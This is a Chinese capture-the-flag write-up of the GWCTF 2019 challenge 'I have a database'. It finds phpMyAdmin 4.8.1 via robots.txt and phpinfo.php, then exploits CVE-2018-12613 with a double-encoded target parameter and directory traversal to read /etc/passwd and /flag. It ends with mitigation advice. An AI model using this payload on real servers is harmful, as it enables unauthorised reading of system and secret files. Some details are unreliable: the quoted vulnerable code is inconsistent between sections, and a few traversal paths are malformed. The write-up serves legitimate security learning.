# Writeup 4 [GWCTF 2019] 我有一个数据库



## 一、题目信息

- **题目名称**：我有一个数据库
- **比赛**：GWCTF 2019
- **考点**：敏感信息泄露、phpMyAdmin 文件包含漏洞（CVE-2018-12613）
- **靶机地址**：`http://0cd37b40-0f39-437c-afcb-11994111f3a9.node5.buuoj.cn:81/`

---

## 二、题目初探

### 2.1 首页分析

访问首页，页面显示乱码（GBK/UTF-8 编码问题），实际内容为：

```
我有一个数据库，但里面什么也没有~
不信你找
```

这暗示了：**存在一个数据库相关的东西**，需要我们去发现。

附上解乱码的程序：

```python
import requests

url = "http://0cd37b40-0f39-437c-afcb-11994111f3a9.node5.buuoj.cn:81/"
response = requests.get(url)

# 方法1：手动指定 UTF-8 解码
response.encoding = 'utf-8'
print(response.text)
```

运行结果：

```python
<!DOCTYPE html>
<html>
<head>
	<title>空的数据库</title>
</head>
<body>
	<h1>我有一个数据库，但里面什么也没有~</h1>
	<h1>不信你找</h1>
</body>
</html>

进程已结束，退出代码为 0
```

### 2.2 源码分析

查看首页源码，没有发现隐藏信息，只是一个简单的 HTML 页面。

---

## 三、信息收集

### 3.1 测试 robots.txt

首先访问 `robots.txt`，这是信息收集的第一步：

```http
http://0cd37b40-0f39-437c-afcb-11994111f3a9.node5.buuoj.cn:81/robots.txt
```

**返回内容**：

```
User-agent: *
Disallow: phpinfo.php
```

这说明存在 `phpinfo.php` 文件。

### 3.2 访问 phpinfo.php

```http
http://0cd37b40-0f39-437c-afcb-11994111f3a9.node5.buuoj.cn:81/phpinfo.php
```

`phpinfo()` 页面泄露了大量敏感信息，关键信息如下：

| 项目                  | 值                                                      |
| --------------------- | ------------------------------------------------------- |
| **DOCUMENT_ROOT**     | `/var/www/html`                                         |
| **disable_functions** | 禁用了 `pcntl_*` 系列函数，但 `system`、`exec` 等未禁用 |
| **allow_url_fopen**   | `On`                                                    |
| **session.save_path** | `/var/lib/php/sessions`                                 |
| **PHP Version**       | 7.2.24-0ubuntu0.18.04.1                                 |
| **Server API**        | Apache 2.0 Handler                                      |
| **Loaded Modules**    | 包含 `mod_php7`                                         |

### 3.3 目录扫描

根据题目名称"我有一个数据库"，猜测可能存在：

- phpMyAdmin 管理后台
- SQLite 数据库文件
- 数据库备份文件

#### 测试的目录/文件列表

| 路径               | 状态  | 说明     |
| ------------------ | ----- | -------- |
| `/phpmyadmin/`     | ✅ 200 | 存在！   |
| `/phpMyAdmin/`     | ✅ 200 | 同样存在 |
| `/db.sqlite`       | ❌ 404 | 不存在   |
| `/database.sqlite` | ❌ 404 | 不存在   |
| `/data.db`         | ❌ 404 | 不存在   |
| `/flag.db`         | ❌ 404 | 不存在   |
| `/www.zip`         | ❌ 404 | 不存在   |
| `/backup.zip`      | ❌ 404 | 不存在   |
| `/admin/`          | ❌ 404 | 不存在   |
| `/sqlite/`         | ❌ 404 | 不存在   |
| `/.git/`           | ❌ 404 | 不存在   |

### 3.4 发现 phpMyAdmin

成功访问 phpMyAdmin 后台：

```http
http://0cd37b40-0f39-437c-afcb-11994111f3a9.node5.buuoj.cn:81/phpmyadmin/
```

页面显示了 phpMyAdmin 的登录界面，版本信息为 **4.8.1：**

![db01-1776650361496-2](https://raw.gitcode.com/hengdonghui/pic-blog/raw/main/db01-1776650361496-2-1776650436787-4.jpg)



---

## 四、phpMyAdmin 信息收集

### 4.1 数据库

可访问的数据库：

- `information_schema`（系统库）
- `test`（测试库）

### 4.2 查看 test 数据库

点击 `test` 数据库，发现 **没有任何表**，是空的。

```
show tables in test
```

返回结果：

```
MySQL 返回的查询结果为空 (即零行)。 (查询花费 0.0003 秒。)
show tables in test
```

### 4.3 版本漏洞确认

phpMyAdmin 4.8.1 存在一个著名的**本地文件包含漏洞**：**CVE-2018-12613**

这个漏洞可以读取服务器上的任意文件。

---

## 五、CVE-2018-12613 漏洞详解

### 5.1 漏洞影响版本

- phpMyAdmin 4.8.0
- phpMyAdmin 4.8.1

### 5.2 漏洞原理

该漏洞存在于 `index.php` 文件中。核心代码如下：

```php
// index.php 中的关键代码
if (! empty($_REQUEST['target']) 
    && is_string($_REQUEST['target']) 
    && ! preg_match('/^index/', $_REQUEST['target']) 
    && ! in_array($_REQUEST['target'], $target_blacklist) 
) {
    include $_REQUEST['target'];
    exit;
}
```

**漏洞攻击过程**：

1. 参数 `target` 被直接传递给 `include()` 函数
2. 虽然有一个黑名单过滤，但可以通过二次 URL 编码绕过
3. 结合 `?` 的二次编码 `%253f` 可以绕过检测
4. 使用 `../` 进行目录穿越，读取任意文件

### 5.3 Payload 构造原理

```
原始：?target=db_sql.php?/../../../../../../flag
URL编码一次：?target=db_sql.php%3f/../../../../../../flag
URL编码二次：?target=db_sql.php%253f/../../../../../../flag
```

- `%253f` 解码后是 `%3f`，再解码是 `?`
- 服务器处理时，`db_sql.php?` 被当作文件名，`?` 后面的内容被忽略
- 实际上包含的是 `../../../../../../flag` 路径的文件

### 5.4 目录穿越说明

```
/phpmyadmin/index.php?target=db_sql.php%253f/../../../../../../flag
```

| 路径部分                  | 作用                              |
| ------------------------- | --------------------------------- |
| `/phpmyadmin/index.php`   | 漏洞文件                          |
| `?target=`                | 参数                              |
| `db_sql.php%253f`         | 绕过检测的"诱饵"                  |
| `/../../../../../../flag` | 向上穿越6级到根目录，读取 `/flag` |

从 `/var/www/html/phpmyadmin/index.php` 向上：

- `..` → `/var/www/html/phpmyadmin`
- `..` → `/var/www/html`
- `..` → `/var/www`
- `..` → `/var`
- `..` → `/`
- `..` → `/`（再多一级也无妨）

最终读取 `/flag` 文件。

---

## 六、漏洞攻击过程

### 6.1 验证漏洞存在

先尝试读取 `/etc/passwd` 确认漏洞可用：

```http
http://f04b3882-43ed-49e1-8dfa-72af4b16f74a.node5.buuoj.cn:81/phpmyadmin/index.php?target=db_sql.php%253f/../../../../../../etc/passwd
```

**页面返回内容**：

![db02-1776659433931-7](https://raw.gitcode.com/hengdonghui/pic-blog/raw/main/db02-1776659433931-7-1776659529044-9.jpg)

确认漏洞存在！

### 6.2 尝试读取 flag

根据 CTF 题目惯例，flag 通常位于根目录下：

```http
http://f04b3882-43ed-49e1-8dfa-72af4b16f74a.node5.buuoj.cn:81/phpmyadmin/index.php?target=db_sql.php%253f/../../../../../../flag
```

**页面返回内容**：

```
flag{f4b7f753-5a50-4220-9385-a944f9a61938}
```

### 6.3 其他尝试

如果 `/flag` 不存在，还可以尝试以下路径：

| Payload                                   | 目标文件           |
| ----------------------------------------- | ------------------ |
| `.../../../../../../../flag.txt`          | `/flag.txt`        |
| `.../../../../../../../var/www/html/flag` | Web 目录下的 flag  |
| `.../../../../../../../root/flag`         | root 目录下的 flag |
| `.../../../../../../../home/ctf/flag`     | ctf 用户目录       |

---

## 七、完整攻击流程总结

```
┌─────────────────────────────────────────────────────────────────┐
│  步骤1：信息收集                                                   │
│  ├── 访问 /robots.txt → 发现 phpinfo.php                          │
│  └── 访问 /phpinfo.php → 获取系统信息、路径                          │
└─────────────────────────────────────────────────────────────────┘
                                │
                                ▼
┌─────────────────────────────────────────────────────────────────┐
│  步骤2：发现 phpMyAdmin                                           │
│  └── 目录扫描或猜测 → 发现 /phpmyadmin/                            │                             │
└─────────────────────────────────────────────────────────────────┘
                                │
                                ▼
┌─────────────────────────────────────────────────────────────────┐
│  步骤3：版本识别                                                   │
│  └── phpMyAdmin 4.8.1 → 存在 CVE-2018-12613 文件包含漏洞            │
└─────────────────────────────────────────────────────────────────┘
                                │
                                ▼
┌─────────────────────────────────────────────────────────────────┐
│  步骤4：漏洞攻击                                                   │
│  ├── 验证：读取 /etc/passwd                                       │
│  └── 读取：/flag → 获得 flag                                      │
└─────────────────────────────────────────────────────────────────┘
```

---

## 八、CVE-2018-12613 技术细节

### 8.1 漏洞代码位置

文件：`phpMyAdmin-4.8.1/index.php`

```php
// 第 50-60 行左右
if (isset($_REQUEST['target']) && is_string($_REQUEST['target'])) {
    $target = $_REQUEST['target'];
    $target = urldecode($target);  // 一次URL解码
    
    // 黑名单检查
    if (! preg_match('/^index/', $target) 
        && ! in_array($target, $target_blacklist)
    ) {
        include $target;  // 危险！直接包含
        return;
    }
}
```

### 8.2 绕过原理

1. `$target` 先经过一次 `urldecode()`
2. 我们传入 `%253f`，第一次解码变成 `%3f`
3. 检查时 `%3f` 不匹配黑名单
4. 但在 `include()` 时，PHP 会再次解码路径
5. `%3f` 变成 `?`，使得文件名被截断
6. `../` 目录穿越生效

### 8.3 黑名单内容

```php
$target_blacklist = array (
    'import.php', 'export.php'
);
```

`db_sql.php` 不在黑名单中，因此可用。

---

## 九、防御措施

### 9.1 升级 phpMyAdmin

升级到 **4.8.2** 或更高版本，该漏洞已被修复。

### 9.2 代码层面的防御

```php
// 安全的文件包含方式
$allowed_targets = ['db_sql.php', 'sql.php', 'tbl_sql.php'];
if (in_array($target, $allowed_targets)) {
    include $target;
} else {
    die('Invalid target');
}
```

### 9.3 服务器配置

```apache
# 禁止访问敏感文件
<FilesMatch "^(flag|config\.inc\.php)">
    Order Deny,Allow
    Deny from all
</FilesMatch>
```

### 9.4 删除 phpinfo.php

生产环境不应保留 `phpinfo.php` 文件，它会泄露大量敏感信息。

---

## 十、参考资料

1. [CVE-2018-12613 官方公告](https://www.phpmyadmin.net/security/PMASA-2018-4/)
2. [phpMyAdmin 4.8.1 文件包含漏洞分析](https://www.freebuf.com/vuls/175204.html)
3. [CTF Wiki - 文件包含漏洞](https://ctf-wiki.org/web/php/fileinclude/)

---

**Writeup 完成日期**：2026年4月20日
**靶机平台**：BUUCTF 

**漏洞利用**：CVE-2018-12613（phpMyAdmin LFI）
